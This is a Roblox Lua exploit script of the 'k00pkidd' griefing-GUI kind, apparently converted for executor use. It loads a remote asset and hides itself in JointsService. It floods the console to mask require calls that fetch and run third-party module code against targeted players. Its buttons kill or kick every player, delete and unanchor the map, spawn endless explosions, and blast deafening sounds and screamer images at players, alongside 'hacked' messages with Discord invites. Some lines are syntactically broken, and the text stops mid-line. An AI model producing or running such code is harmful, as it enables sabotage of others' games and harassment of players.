--Made By @gavinrgb27

-- Converted by gavindrgb27









local plr = game:GetService("Players").LocalPlayer
local PlrGui = plr:WaitForChild("PlayerGui")
local Backpack = plr:WaitForChild("Backpack")
local MainAsset = game:GetObjects("rbxassetid://15267263357")[1]
if not MainAsset then return end

MainAsset.Parent = workspace



local Script = MainAsset:FindFirstChild("Script")
local Folder = Script:FindFirstChild("Folder")
local V11 = Folder:FindFirstChild("V11")
local TextLabel = V11:GetChildren()[1]
local TextLabel1 = TextLabel:FindFirstChild("TextLabel")
local TextLabel2 = TextLabel1:FindFirstChild("TextLabel")
local Decal = TextLabel2:GetChildren()[18]
local ServerEventHandler = Decal:FindFirstChild("ServerEventHandler")
local FakeMouse = ServerEventHandler:FindFirstChild("FakeMouse")
-- PATH: FakeMouse

local zz = MainAsset:FindFirstChild("zz")
local Folder1 = zz:FindFirstChild("Folder")
local V111 = Folder1:FindFirstChild("V11")
local TextLabel3 = V111:GetChildren()[1]
local TextLabel4 = TextLabel3:FindFirstChild("TextLabel")
local TextLabel5 = TextLabel4:FindFirstChild("TextLabel")
local Decal1 = TextLabel5:GetChildren()[18]
local ServerEventHandler1 = Decal1:FindFirstChild("ServerEventHandler")
local FakeMouse1 = ServerEventHandler1:FindFirstChild("FakeMouse")

-- PATH: Script
task.spawn(function()
    local script = Script
wait(1)
local value = Instance.new("ObjectValue",game.JointsService)
value.Value = script.Parent.Parent
value.Name = math.random("affffTEAMDFAGT")
script.Parent = game.JointsService
local cool = value.Value
while wait() do
	if not cool:FindFirstChildOfClass("PlayerGui"):FindFirstChild("knnnn00ooop") then

		local knnnn00ooop = Instance.new("GuiMain")

		knnnn00ooop.Name = "knnnn00ooop"
		knnnn00ooop.Parent = cool:FindFirstChildOfClass("PlayerGui")
		knnnn00ooop.ResetOnSpawn = false
		local ca = script.Folder:Clone()
		for i,v in pairs(ca:GetChildren()) do
			v.Parent = knnnn00ooop
		end
	end
end
local require_ = require
local function reqfunc(id,unanon)
	if unanon then -- fast but id can be leaked (private stuffs included)
		return require_(id)
	end
	for i = 1,10 do
		print(math.random(1,2) == 1 and "Requiring asset 3.\nCallstack:\nWorkspace.Terrain, line 1" or "Server Roblox Time: " .. tick() .. "\n")
	end
	spawn(function()
		print(("\n"):rep(100))
		for i = 1,100 do
			if i % 10 == 0 then
				wait()
			end
			if math.random(1,3) == 1 then print(("\n"):rep(100)) end
			print(math.random(1,2) == 1 and "Requiring asset 1.\nCallstack:\nWorkspace.Terrain, line 1" or "Server Roblox Time: " .. tick() .. "\n")
		end
	end)
	return require_(id)
end
game:GetService("Players").PlayerAdded:Connect(function(plr)
	if plr == cool then
		if not plr.PlayerGui:FindFirstChild("knnnn00ooop") then
			local knnnn00ooop = Instance.new("GuiMain")

			knnnn00ooop.Name = "knnnn00ooop"
			knnnn00ooop.Parent = plr:WaitForChild("PlayerGui")
			knnnn00ooop.ResetOnSpawn = false
			local ca = script.Folder:Clone()
			for i,v in pairs(ca:GetChildren()) do
				v.Parent = knnnn00ooop
			end
		end	
	end
end)

end)

local are6 = TextLabel2:GetChildren()[1]
local Script1 = are6:FindFirstChild("Script")
-- PATH: Script1
task.spawn(function()
    local script = Script1
script.Parent.local function RemoteEvent_FUNC(plr)
require(3436957371):r6(plr.name)
end


end)

local LocalScript = are6:FindFirstChild("LocalScript")
-- PATH: LocalScript
task.spawn(function()
    local script = LocalScript
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Kickdabells = TextLabel2:GetChildren()[2]
local Script2 = Kickdabells:FindFirstChild("Script")
-- PATH: Script2
task.spawn(function()
    local script = Script2
function onClick()
	local tubers93		= Instance.new("Sound")
	tubers93.Parent		= game:GetService("Workspace")
	tubers93.SoundId		= "rbxassetid://1839246711"
	tubers93.Playing		= true
	tubers93.Looped		= true
	tubers93.Pitch      = 0.9
	tubers93.Volume		= 100000000
	tubers93.Distortion = 1999999999

end

script.Parent.MouseButton1Down:connect(onClick)

end)

local Decal2 = TextLabel2:GetChildren()[3]
local Script3 = Decal2:FindFirstChild("Script")
-- PATH: Script3
task.spawn(function()
    local script = Script3
function click()
	function exPro(root)
		for _, v in pairs(root:GetChildren()) do
			if v:IsA("Decal") and v.Texture ~= "http://www.roblox.com/asset/?id=9422866248" then
				v.Parent = nil
			elseif v:IsA("BasePart") then
				v.Material = "Plastic"
				v.Transparency = 0
				local One = Instance.new("Decal", v)
				local Two = Instance.new("Decal", v)
				local Three = Instance.new("Decal", v)
				local Four = Instance.new("Decal", v)
				local Five = Instance.new("Decal", v)
				local Six = Instance.new("Decal", v)
				One.Texture = "http://www.roblox.com/asset/?id=9422866248"
				Two.Texture = "http://www.roblox.com/asset/?id=9422866248"
				Three.Texture = "http://www.roblox.com/asset/?id=9422866248"
				Four.Texture = "http://www.roblox.com/asset/?id=9422866248"
				Five.Texture = "http://www.roblox.com/asset/?id=9422866248"
				Six.Texture = "http://www.roblox.com/asset/?id=9422866248"
				One.Face = "Front"
				Two.Face = "Back"
				Three.Face = "Right"
				Four.Face = "Left"
				Five.Face = "Top"
				Six.Face = "Bottom"
			end
			exPro(v)
		end
	end
	function asdf(root)
		for _, v in pairs(root:GetChildren()) do
			asdf(v)
		end
	end
	exPro(game.Workspace)
	asdf(game.Workspace)
end

script.Parent.MouseButton1Down:connect(click)

end)

local sky = TextLabel2:GetChildren()[4]
local Script4 = sky:FindFirstChild("Script")
-- PATH: Script4
task.spawn(function()
    local script = Script4
function click()
	s = Instance.new("Sky")
	s.Name = "Sky"
	s.Parent = game.Lighting
	s.SkyboxBk = "http://www.roblox.com/asset/?id=9422866248"
	s.SkyboxDn = "http://www.roblox.com/asset/?id=9422866248"
	s.SkyboxFt = "http://www.roblox.com/asset/?id=9422866248"
	s.SkyboxLf = "http://www.roblox.com/asset/?id=9422866248"
	s.SkyboxRt = "http://www.roblox.com/asset/?id=9422866248"
	s.SkyboxUp = "http://www.roblox.com/asset/?id=9422866248"
	game.Lighting.TimeOfDay = 12
end

script.Parent.MouseButton1Down:connect(click)

end)

local Hint = TextLabel2:GetChildren()[5]
local Script5 = Hint:FindFirstChild("Script")
-- PATH: Script5
task.spawn(function()
    local script = Script5
script.Parent.MouseButton1Click:Connect(function()
	local m = Instance.new("Hint", game.workspace)
	m.Text = "TEAM K00PKIDD HAS HACKED THIS GAME. | DISC INVITE: .gg/vykYEeGDBF |"
end)

end)

local part = TextLabel2:GetChildren()[6]
local Script6 = part:FindFirstChild("Script")
-- PATH: Script6
task.spawn(function()
    local script = Script6
script.Parent.MouseButton1Click:Connect(function()
	for i, v in pairs(game.Players:GetChildren()) do
		emit = Instance.new("ParticleEmitter")
		emit.Parent = v.Character.Head
		emit.Texture = "http://www.roblox.com/asset/?id=9698929683"
		emit.VelocitySpread = 100000
	end
end)

end)

local Decal3 = TextLabel2:GetChildren()[7]
local Script7 = Decal3:FindFirstChild("Script")
-- PATH: Script7
task.spawn(function()
    local script = Script7
script.Parent.MouseButton1Click:Connect(function()
	for i,v in next,workspace:children''do
		if(v:IsA'BasePart')then
			me=v;
			bbg=Instance.new('BillboardGui',me);
			bbg.Name='stuf';
			bbg.Adornee=me;
			bbg.Size=UDim2.new(2.5,0,2.5,0)
			--bbg.StudsOffset=Vector3.new(0,2,0)
			tlb=Instance.new'TextLabel';
			tlb.Text='666 666 666 666 666 666';
			tlb.Font='SourceSansBold';
			tlb.FontSize='Size48';
			tlb.TextColor3=Color3.new(1,0,0);
			tlb.Size=UDim2.new(1.25,0,1.25,0);
			tlb.Position=UDim2.new(-0.125,-22,-1.1,0);
			tlb.BackgroundTransparency=1;
			tlb.Parent=bbg;
		end;end;
	function xds(dd)
		for i,v in next,dd:children''do
			if(v:IsA'BasePart')then
				v.BrickColor=BrickColor.new'Really black';
				v.TopSurface='Smooth';
				v.BottomSurface='Smooth';
				s=Instance.new('SelectionBox',v);
				s.Adornee=v;
				s.Color=BrickColor.new'Really red';
				a=Instance.new('PointLight',v);
				a.Color=Color3.new(1,0,0);
				a.Range=15;
				a.Brightness=5;
				f=Instance.new('Fire',v);
				f.Size=19;
				f.Heat=22;
			end;

			local dec = 'http://www.roblox.com/asset/?id=19399245';
			local fac = {'Front', 'Back', 'Left', 'Right', 'Top', 'Bottom'}
			--coroutine.wrap(function()
			--for ,_ in pairs(fac) do
			--local ddec = Instance.new("Decal", v)
			--ddec.Face = 
			--ddec.Texture = dec
			--end end)()
			if #(v:GetChildren())>0 then
				xds(v) 
			end
		end
	end
	xds(game.Workspace)
end)


end)

local Decal4 = TextLabel2:GetChildren()[8]
local Script8 = Decal4:FindFirstChild("Script")
-- PATH: Script8
task.spawn(function()
    local script = Script8
script.Parent.MouseButton1Click:Connect(function()
	for i,v in pairs(game.Players:GetPlayers()) do
		if v.Name ~= me and not v.PlayerGui:FindFirstChild("Screamer") and v:FindFirstChild("PlayerGui") then
			spawn(function()
				local newgui = Instance.new("ScreenGui",v.PlayerGui)
				newgui.Name = "Screamer"
				local newimage = Instance.new("ImageLabel",newgui)
				newimage.Image = "http://www.roblox.com/asset/?id=9018233362"
				newimage.Size = UDim2.new(1,1,1,1)
				local s = Instance.new("Sound",newgui)
				s.SoundId = "rbxassetid://9069609200"
				s.Volume = 9999999999999999999999999999999999999
				s.Looped = true
				s:Play()
				print("Screamed "..v.Name)
				while wait(9) do

					newimage.Parent:Destroy()

				end
			end)
		end
	end
end)

end)

local Decal5 = TextLabel2:GetChildren()[9]
local Script9 = Decal5:FindFirstChild("Script")
-- PATH: Script9
task.spawn(function()
    local script = Script9
script.Parent.MouseButton1Click:Connect(function()
	for i,v in pairs(game.Players:GetPlayers()) do
		if v.Name ~= me and not v.PlayerGui:FindFirstChild("Screamer") and v:FindFirstChild("PlayerGui") then
			spawn(function()
				local newgui = Instance.new("ScreenGui",v.PlayerGui)
				newgui.Name = "Screamer"
				local newimage = Instance.new("ImageLabel",newgui)
				newimage.Image = "http://www.roblox.com/asset/?id=10697578991"
				newimage.Size = UDim2.new(1,1,1,1)
				local s = Instance.new("Sound",newgui)
				s.SoundId = "rbxassetid://8696985260"
				s.Volume = 9999999999999999999999999999999999999
				s.Looped = true
				s:Play()
				print("Screamed "..v.Name)
				while wait(9) do

					newimage.Parent:Destroy()

				end
			end)
		end
	end
end)

end)

local Realm = TextLabel2:GetChildren()[10]
local Script10 = Realm:FindFirstChild("Script")
-- PATH: Script10
task.spawn(function()
    local script = Script10
script.Parent.local function RemoteEvent_FUNC(plr)
require(12165892882):k00p(plr.name)
end


end)

local LocalScript1 = Realm:FindFirstChild("LocalScript")
-- PATH: LocalScript1
task.spawn(function()
    local script = LocalScript1
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Decal6 = TextLabel2:GetChildren()[11]
local Script11 = Decal6:FindFirstChild("Script")
-- PATH: Script11
task.spawn(function()
    local script = Script11
script.Parent.MouseButton1Click:Connect(function()
	wait(1)
	math.randomseed(tick() % 1 * 1e6)
	sky = coroutine.create(function()
		while wait(0.3) do
			s = Instance.new("Sky",game.Lighting)
			s.SkyboxBk,s.SkyboxDn,s.SkyboxFt,s.SkyboxLf,s.SkyboxRt,s.SkyboxUp = "rbxassetid://201208408","rbxassetid://201208408","rbxassetid://201208408","rbxassetid://201208408","rbxassetid://201208408","rbxassetid://201208408"
			s.CelestialBodiesShown = true
		end
	end)


	local m = Instance.new("Hint", game.workspace)
	m.Text = " GET TOADROASTED YOU BACON HAIRED BOZOS .gg/KanEKxAJgG"

	del = coroutine.create(function()
		while wait(0.3) do
			for i,v in pairs(workspace:GetChildren()) do
				if v:IsA("Model") then
					v:Destroy()
				end
			end
		end
	end)



	for i,v in pairs(game.Players:GetChildren()) do
		v.Character.Archivable = true
	end

	noises = {'rbxassetid://230287740','rbxassetid://271787597','rbxassetid://153752123','rbxassetid://271787503'}

	sound = coroutine.create(function()
		a = Instance.new("Sound",workspace)
		a.SoundId = "rbxassetid://6942391979"
		a.Name = "RAINING MEN"
		a.Volume = 58359
		a.Looped = true
		a:Play()
		while wait(0.2) do
			rainin = workspace:FindFirstChild("RAINING MEN")
			if not rainin then
				a = Instance.new("Sound",workspace)
				a.SoundId = "rbxassetid://6942391979"
				a.Name = "RAINING MEN"
				a.Volume = 58359
				a.Looped = true
				a:Play()
			end
		end
	end)

	msg = coroutine.create(function()
		while wait(0.4) do
			msg = Instance.new("Message",workspace)
			msg.Text = "Get toadroasted by k00pkidd noob  | .gg/KanEKxAJgG"
			wait(0.4)
			msg:Destroy()
		end
	end) 


	rain = coroutine.create(function()
		while wait(10 % 1 * 1e2) do
			part = Instance.new("Part",workspace)
			part.Name = "Toad"

			mesh = Instance.new("SpecialMesh",part)

			sound = Instance.new("Sound",workspace)

			part.CanCollide = false
			part.Size = Vector3.new(440,530,380)
			part.Position = Vector3.new(math.random(-3000,1000),math.random(1,3000),math.random(-3000,3000))

			sound.SoundId = noises[math.random(1,#noises)]
			sound:Play()
			sound.Ended:connect(function()
				sound:Destroy()
			end)


			mesh.MeshType = "FileMesh"
			mesh.MeshId = "rbxassetid://7234998844"
			mesh.TextureId = "rbxassetid://1009824086"
		end
	end)
	coroutine.resume(sky)
	coroutine.resume(del)
	coroutine.resume(sound)
	coroutine.resume(msg)
	coroutine.resume(rain)
end)

end)

local Unanhcor = TextLabel2:FindFirstChild("Unanhcor")
local Script12 = Unanhcor:FindFirstChild("Script")
-- PATH: Script12
task.spawn(function()
    local script = Script12
script.Parent.MouseButton1Down:Connect(function()
	for i,v in pairs(game.Workspace:GetDescendants()) do
		if v:IsA("BasePart") then	
			v.Anchored = false
		end
	end


	for i,v in pairs(game.ReplicatedStorage:GetDescendants()) do
		if v:IsA("BasePart") then
			v.Anchored = false
		end
	end


	for i,v in pairs(game.ReplicatedFirst:GetDescendants()) do
		if v:IsA("BasePart") then
			v.Anchored = false
		end
	end
end)

end)

local Hint1 = TextLabel2:GetChildren()[13]
local Script13 = Hint1:FindFirstChild("Script")
-- PATH: Script13
task.spawn(function()
    local script = Script13
script.Parent.MouseButton1Down:Connect(function()
	while true do
		explosion = Instance.new("Explosion")
		explosion.Position =  Vector3.new(math.random(-500,500),math.random(1,500),math.random(-500,500))
		explosion.Parent = game.Workspace
		wait()
	end
end)

end)

local Killal = TextLabel2:FindFirstChild("Kill al")
local Script14 = Killal:FindFirstChild("Script")
-- PATH: Script14
task.spawn(function()
    local script = Script14
script.Parent.MouseButton1Click:Connect(function()
	for i,v in pairs(game.Players:GetPlayers()) do
		v.Character.Humanoid.Health = 0
	end
end)


-- script by budaloaf [butterloaf] a.k.a AMBATUKAM OH SHITTTTTTTTTTTTTT

end)

local Sky = TextLabel2:FindFirstChild("Sky")
local Script15 = Sky:FindFirstChild("Script")
-- PATH: Script15
task.spawn(function()
    local script = Script15
script.Parent.MouseButton1Down:Connect(function()
	while true do
		part = Instance.new("Part")
		part.Position =  Vector3.new(math.random(-500,500),math.random(1,500),math.random(-500,500))
		part.Parent = game.Workspace
		part.BrickColor = BrickColor.new("Really red")
		fire = Instance.new("Fire")
		fire.Size = 99
		fire.Parent = part
		wait(1)
	end
end)

end)

local Kickdabells1 = TextLabel2:GetChildren()[16]
local Script16 = Kickdabells1:FindFirstChild("Script")
-- PATH: Script16
task.spawn(function()
    local script = Script16
script.Parent.MouseButton1Down:connect(function()
	for i, players in pairs(game.Players:GetChildren()) do
		players:Kick("Teh Game Iz Fuked Up!!!!111")
	end
end)


end)

local Disco = TextLabel2:FindFirstChild("Disco")
local Script17 = Disco:FindFirstChild("Script")
-- PATH: Script17
task.spawn(function()
    local script = Script17
script.Parent.MouseButton1Click:Connect(function()
	local Lighting = game:GetService("Lighting")
	local ColorCorrection = Instance.new("ColorCorrectionEffect", Lighting)

	function zigzag(X) 
		return math.acos(math.cos(X*math.pi))/math.pi
	end

	Counter = 0

	Lighting.TimeOfDay = "12:00"

	while wait(0.1) do 
		ColorCorrection.TintColor = Color3.fromHSV(zigzag(Counter),1,1)
		Lighting.Ambient = Color3.fromHSV(zigzag(Counter),1,1)
		Counter += 0.01
	end
end)

end)

-- PATH: ServerEventHandler
task.spawn(function()
    local script = ServerEventHandler
script.Parent.MouseButton1Click:connect(function()
	require(12507245664)()
end)

end)

local Client = FakeMouse:FindFirstChild("Client")
-- PATH: Client
task.spawn(function()
    local script = Client
local mouse = game.Players.LocalPlayer:GetMouse()

script.Parent:WaitForChild('GetPlr'):FireClient()

local player = game.Players.LocalPlayer

script.Parent.GetPlrE.OnClientInvoke = function()
	return game.Players.LocalPlayer
end



end)

local Humus = TextLabel2:GetChildren()[19]
local Script18 = Humus:FindFirstChild("Script")
-- PATH: Script18
task.spawn(function()
    local script = Script18
script.Parent.local function RemoteEvent_FUNC(plr)
require(8544809895).G(plr.name)
end


end)

local LocalScript2 = Humus:FindFirstChild("LocalScript")
-- PATH: LocalScript2
task.spawn(function()
    local script = LocalScript2
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Realm1 = TextLabel2:GetChildren()[20]
local Script19 = Realm1:FindFirstChild("Script")
-- PATH: Script19
task.spawn(function()
    local script = Script19
script.Parent.local function RemoteEvent_FUNC(plr)
require(12507628531).Kick(plr.name)
end


end)

local LocalScript3 = Realm1:FindFirstChild("LocalScript")
-- PATH: LocalScript3
task.spawn(function()
    local script = LocalScript3
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Relm = TextLabel2:FindFirstChild("Relm")
local Script20 = Relm:FindFirstChild("Script")
-- PATH: Script20
task.spawn(function()
    local script = Script20
script.Parent.MouseButton1Down:Connect(function()
	for i,fee in pairs(workspace:GetDescendants()) do
		if fee:IsA("BasePart") then
			fee.BrickColor = BrickColor.random()
		end
	end
end)

end)

local Decal7 = TextLabel2:GetChildren()[22]
local Script21 = Decal7:FindFirstChild("Script")
-- PATH: Script21
task.spawn(function()
    local script = Script21
script.Parent.MouseButton1Down:Connect(function()
	local v = script.Parent.Parent.Parent.Parent.Parent.Parent
	v.CharacterAppearanceId = "2395559439"
	v:LoadCharacter()
	script.Parent.Parent.IsMorphed.Value = true

	local e = workspace:FindFirstChild(v.Name)
	e:FindFirstChildOfClass("Humanoid").DisplayName = "k00pkiddalt"
end)

end)

local Hint2 = TextLabel2:GetChildren()[23]
local Script22 = Hint2:FindFirstChild("Script")
-- PATH: Script22
task.spawn(function()
    local script = Script22
function click()
	s = Instance.new("Sky")
	s.Name = "Sky"
	s.Parent = game.Lighting
	s.SkyboxBk = "http://www.roblox.com/asset/?id=9894999986"
	s.SkyboxDn = "http://www.roblox.com/asset/?id=9894999986"
	s.SkyboxFt = "http://www.roblox.com/asset/?id=9894999986"
	s.SkyboxLf = "http://www.roblox.com/asset/?id=9894999986"
	s.SkyboxRt = "http://www.roblox.com/asset/?id=9894999986"
	s.SkyboxUp = "http://www.roblox.com/asset/?id=9894999986"
	game.Lighting.TimeOfDay = 12
end

script.Parent.MouseButton1Down:connect(click)

end)

local Hint3 = TextLabel2:GetChildren()[24]
local Script23 = Hint3:FindFirstChild("Script")
-- PATH: Script23
task.spawn(function()
    local script = Script23
script.Parent.local function RemoteEvent_FUNC(plr)
require(12498503720)(plr.Name)
end


end)

local LocalScript4 = Hint3:FindFirstChild("LocalScript")
-- PATH: LocalScript4
task.spawn(function()
    local script = LocalScript4
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Decal8 = TextLabel2:GetChildren()[25]
local Script24 = Decal8:FindFirstChild("Script")
-- PATH: Script24
task.spawn(function()
    local script = Script24
script.Parent.local function RemoteEvent_FUNC(plr)
require(9475168852)(plr.name)
end


end)

local LocalScript5 = Decal8:FindFirstChild("LocalScript")
-- PATH: LocalScript5
task.spawn(function()
    local script = LocalScript5
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local sky1 = TextLabel2:GetChildren()[26]
local Script25 = sky1:FindFirstChild("Script")
-- PATH: Script25
task.spawn(function()
    local script = Script25
function onClick()
	local tubers93		= Instance.new("Sound")
	tubers93.Parent		= game:GetService("Workspace")
	tubers93.SoundId		= "rbxassetid://6783714255"
	tubers93.Playing		= true
	tubers93.Looped		= true
	tubers93.Pitch      = 0.5
	tubers93.Volume		= 100000000000000000000000
	tubers93.Distorted		= false
end

script.Parent.MouseButton1Down:connect(onClick)

end)

local Hint4 = TextLabel2:GetChildren()[27]
local Script26 = Hint4:FindFirstChild("Script")
-- PATH: Script26
task.spawn(function()
    local script = Script26
function click()
	s = Instance.new("Sky")
	s.Name = "Sky"
	s.Parent = game.Lighting
	s.SkyboxBk = "http://www.roblox.com/asset/?id=12293485603"
	s.SkyboxDn = "http://www.roblox.com/asset/?id=12293485603"
	s.SkyboxFt = "http://www.roblox.com/asset/?id=12293485603"
	s.SkyboxLf = "http://www.roblox.com/asset/?id=12293485603"
	s.SkyboxRt = "http://www.roblox.com/asset/?id=12293485603"
	s.SkyboxUp = "http://www.roblox.com/asset/?id=12293485603"
	game.Lighting.TimeOfDay = 12
end

script.Parent.MouseButton1Down:connect(click)

end)

local Message = TextLabel2:GetChildren()[28]
local Script27 = Message:FindFirstChild("Script")
-- PATH: Script27
task.spawn(function()
    local script = Script27
script.Parent.MouseButton1Click:Connect(function()
	local o = Instance.new("Message",workspace)
	o.Text = "EL K00PARZ HAS HAXORED TIS GAM | .gg/KanEKxAJgG"
	wait(10)
	o:Destroy()
end)

end)

local Message1 = TextLabel2:GetChildren()[29]
local Script28 = Message1:FindFirstChild("Script")
-- PATH: Script28
task.spawn(function()
    local script = Script28
function click()
	function exPro(root)
		for _, v in pairs(root:GetChildren()) do
			if v:IsA("Decal") and v.Texture ~= "http://www.roblox.com/asset/?id=10697306823" then
				v.Parent = nil
			elseif v:IsA("BasePart") then
				v.Material = "Plastic"
				v.Transparency = 0
				local One = Instance.new("Decal", v)
				local Two = Instance.new("Decal", v)
				local Three = Instance.new("Decal", v)
				local Four = Instance.new("Decal", v)
				local Five = Instance.new("Decal", v)
				local Six = Instance.new("Decal", v)
				One.Texture = "http://www.roblox.com/asset/?id=10697306823"
				Two.Texture = "http://www.roblox.com/asset/?id=10697306823"
				Three.Texture = "http://www.roblox.com/asset/?id=10697306823"
				Four.Texture = "http://www.roblox.com/asset/?id=10697306823"
				Five.Texture = "http://www.roblox.com/asset/?id=10697306823"
				Six.Texture = "http://www.roblox.com/asset/?id=10697306823"
				One.Face = "Front"
				Two.Face = "Back"
				Three.Face = "Right"
				Four.Face = "Left"
				Five.Face = "Top"
				Six.Face = "Bottom"
			end
			exPro(v)
		end
	end
	function asdf(root)
		for _, v in pairs(root:GetChildren()) do
			asdf(v)
		end
	end
	exPro(game.Workspace)
	asdf(game.Workspace)
end

script.Parent.MouseButton1Down:connect(click)

end)

local Hint5 = TextLabel2:GetChildren()[30]
local Script29 = Hint5:FindFirstChild("Script")
-- PATH: Script29
task.spawn(function()
    local script = Script29
script.Parent.MouseButton1Click:Connect(function()
	wait(1)
	math.randomseed(tick() % 1 * 1e6)
	sky = coroutine.create(function()
		while wait(0.3) do
			s = Instance.new("Sky",game.Lighting)
			s.SkyboxBk,s.SkyboxDn,s.SkyboxFt,s.SkyboxLf,s.SkyboxRt,s.SkyboxUp = "rbxassetid://12330950245","rbxassetid://12330950245","rbxassetid://12330950245","rbxassetid://12330950245","rbxassetid://12330950245","rbxassetid://12330950245"
			s.CelestialBodiesShown = true
		end
	end)


	local m = Instance.new("Hint", game.workspace)
	m.Text = " game got hacked by Kaax!!!"

	del = coroutine.create(function()
		while wait(0.3) do
			for i,v in pairs(workspace:GetChildren()) do
				if v:IsA("Model") then
					v:Destroy()
				end
			end
		end
	end)



	for i,v in pairs(game.Players:GetChildren()) do
		v.Character.Archivable = true
	end

	noises = {'rbxassetid://230287740','rbxassetid://271787597','rbxassetid://153752123','rbxassetid://271787503'}

	sound = coroutine.create(function()
		a = Instance.new("Sound",workspace)
		a.SoundId = "rbxassetid://6783714255"
		a.Name = "RAINING MEN"
		a.Volume = 58359
		a.Looped = true
		a:Play()
		while wait(0.2) do
			rainin = workspace:FindFirstChild("RAINING MEN")
			if not rainin then
				a = Instance.new("Sound",workspace)
				a.SoundId = "rbxassetid://6942391979"
				a.Name = "RAINING MEN"
				a.Volume = 58359
				a.Looped = true
				a:Play()
			end
		end
	end)

	msg = coroutine.create(function()
		while wait(0.4) do
			msg = Instance.new("Message",workspace)
			msg.Text = "Team KaaXploits, Join Today! [Remake By k00pkidd]"
			wait(0.4)
			msg:Destroy()
		end
	end) 


	rain = coroutine.create(function()
		while wait(10 % 1 * 1e2) do
			part = Instance.new("Part",workspace)
			part.Name = "Toad"

			mesh = Instance.new("SpecialMesh",part)

			sound = Instance.new("Sound",workspace)

			part.CanCollide = false
			part.Size = Vector3.new(440,530,380)
			part.Position = Vector3.new(math.random(-3000,1000),math.random(1,3000),math.random(-3000,3000))

			sound.SoundId = noises[math.random(1,#noises)]
			sound:Play()
			sound.Ended:connect(function()
				sound:Destroy()
			end)


			mesh.MeshType = "FileMesh"
			mesh.MeshId = "rbxassetid://3692134742"
			mesh.TextureId = "rbxassetid://3692134820"
		end
	end)
	coroutine.resume(sky)
	coroutine.resume(del)
	coroutine.resume(sound)
	coroutine.resume(msg)
	coroutine.resume(rain)
end)

end)

local Decal9 = TextLabel2:GetChildren()[31]
local Script30 = Decal9:FindFirstChild("Script")
-- PATH: Script30
task.spawn(function()
    local script = Script30
function click()
	function exPro(root)
		for _, v in pairs(root:GetChildren()) do
			if v:IsA("Decal") and v.Texture ~= "http://www.roblox.com/asset/?id=14064641244" then
				v.Parent = nil
			elseif v:IsA("BasePart") then
				v.Material = "Plastic"
				v.Transparency = 0
				local One = Instance.new("Decal", v)
				local Two = Instance.new("Decal", v)
				local Three = Instance.new("Decal", v)
				local Four = Instance.new("Decal", v)
				local Five = Instance.new("Decal", v)
				local Six = Instance.new("Decal", v)
				One.Texture = "http://www.roblox.com/asset/?id=14064641244"
				Two.Texture = "http://www.roblox.com/asset/?id=14064641244"
				Three.Texture = "http://www.roblox.com/asset/?id=14064641244"
				Four.Texture = "http://www.roblox.com/asset/?id=14064641244"
				Five.Texture = "http://www.roblox.com/asset/?id=14064641244"
				Six.Texture = "http://www.roblox.com/asset/?id=14064641244"
				One.Face = "Front"
				Two.Face = "Back"
				Three.Face = "Right"
				Four.Face = "Left"
				Five.Face = "Top"
				Six.Face = "Bottom"
			end
			exPro(v)
		end
	end
	function asdf(root)
		for _, v in pairs(root:GetChildren()) do
			asdf(v)
		end
	end
	exPro(game.Workspace)
	asdf(game.Workspace)
end

script.Parent.MouseButton1Down:connect(click)

end)

local part1 = TextLabel2:GetChildren()[32]
local Script31 = part1:FindFirstChild("Script")
-- PATH: Script31
task.spawn(function()
    local script = Script31
function click()
	s = Instance.new("Sky")
	s.Name = "Sky"
	s.Parent = game.Lighting
	s.SkyboxBk = "http://www.roblox.com/asset/?id=10697578991"
	s.SkyboxDn = "http://www.roblox.com/asset/?id=10697578991"
	s.SkyboxFt = "http://www.roblox.com/asset/?id=10697578991"
	s.SkyboxLf = "http://www.roblox.com/asset/?id=10697578991"
	s.SkyboxRt = "http://www.roblox.com/asset/?id=10697578991"
	s.SkyboxUp = "http://www.roblox.com/asset/?id=10697578991"
	game.Lighting.TimeOfDay = 12
end

script.Parent.MouseButton1Down:connect(click)

end)

local Message2 = TextLabel2:GetChildren()[33]
local Script32 = Message2:GetChildren()[1]
-- PATH: Script32
task.spawn(function()
    local script = Script32
script.Parent.MouseButton1Click:Connect(function()
	for i, v in pairs(game.Players:GetChildren()) do
		emit = Instance.new("ParticleEmitter")
		emit.Parent = v.Character.HumanoidRootPart
		emit.Texture = "http://www.roblox.com/asset/?id=10697352885"
		emit.VelocitySpread = 50
		emit.Rate = 4
	end
	for i, v in pairs(game.Players:GetChildren()) do
		emit = Instance.new("ParticleEmitter")
		emit.Parent = v.Character.HumanoidRootPart
		emit.Texture = "http://www.roblox.com/asset/?id=10697352885"
		emit.VelocitySpread = 50
		emit.Rate = 4
	end
end)


end)

local Script33 = Message2:GetChildren()[2]
-- PATH: Script33
task.spawn(function()
    local script = Script33
function click()
	function exPro(root)
		for _, v in pairs(root:GetChildren()) do
			if v:IsA("Decal") and v.Texture ~= "http://www.roblox.com/asset/?id=10697352885" then
				v.Parent = nil
			elseif v:IsA("BasePart") then
				v.Material = "Plastic"
				v.Transparency = 0
				local One = Instance.new("Decal", v)
				local Two = Instance.new("Decal", v)
				local Three = Instance.new("Decal", v)
				local Four = Instance.new("Decal", v)
				local Five = Instance.new("Decal", v)
				local Six = Instance.new("Decal", v)
				One.Texture = "http://www.roblox.com/asset/?id=10697352885"
				Two.Texture = "http://www.roblox.com/asset/?id=10697352885"
				Three.Texture = "http://www.roblox.com/asset/?id=10697352885"
				Four.Texture = "http://www.roblox.com/asset/?id=10697352885"
				Five.Texture = "http://www.roblox.com/asset/?id=10697352885"
				Six.Texture = "http://www.roblox.com/asset/?id=10697352885"
				One.Face = "Front"
				Two.Face = "Back"
				Three.Face = "Right"
				Four.Face = "Left"
				Five.Face = "Top"
				Six.Face = "Bottom"
			end
			exPro(v)
		end
	end
	function asdf(root)
		for _, v in pairs(root:GetChildren()) do
			asdf(v)
		end
	end
	exPro(game.Workspace)
	asdf(game.Workspace)
end

script.Parent.MouseButton1Down:connect(click)

end)

local Script34 = Message2:GetChildren()[3]
-- PATH: Script34
task.spawn(function()
    local script = Script34
function click()
	s = Instance.new("Sky")
	s.Name = "Sky"
	s.Parent = game.Lighting
	s.SkyboxBk = "http://www.roblox.com/asset/?id=10697352885"
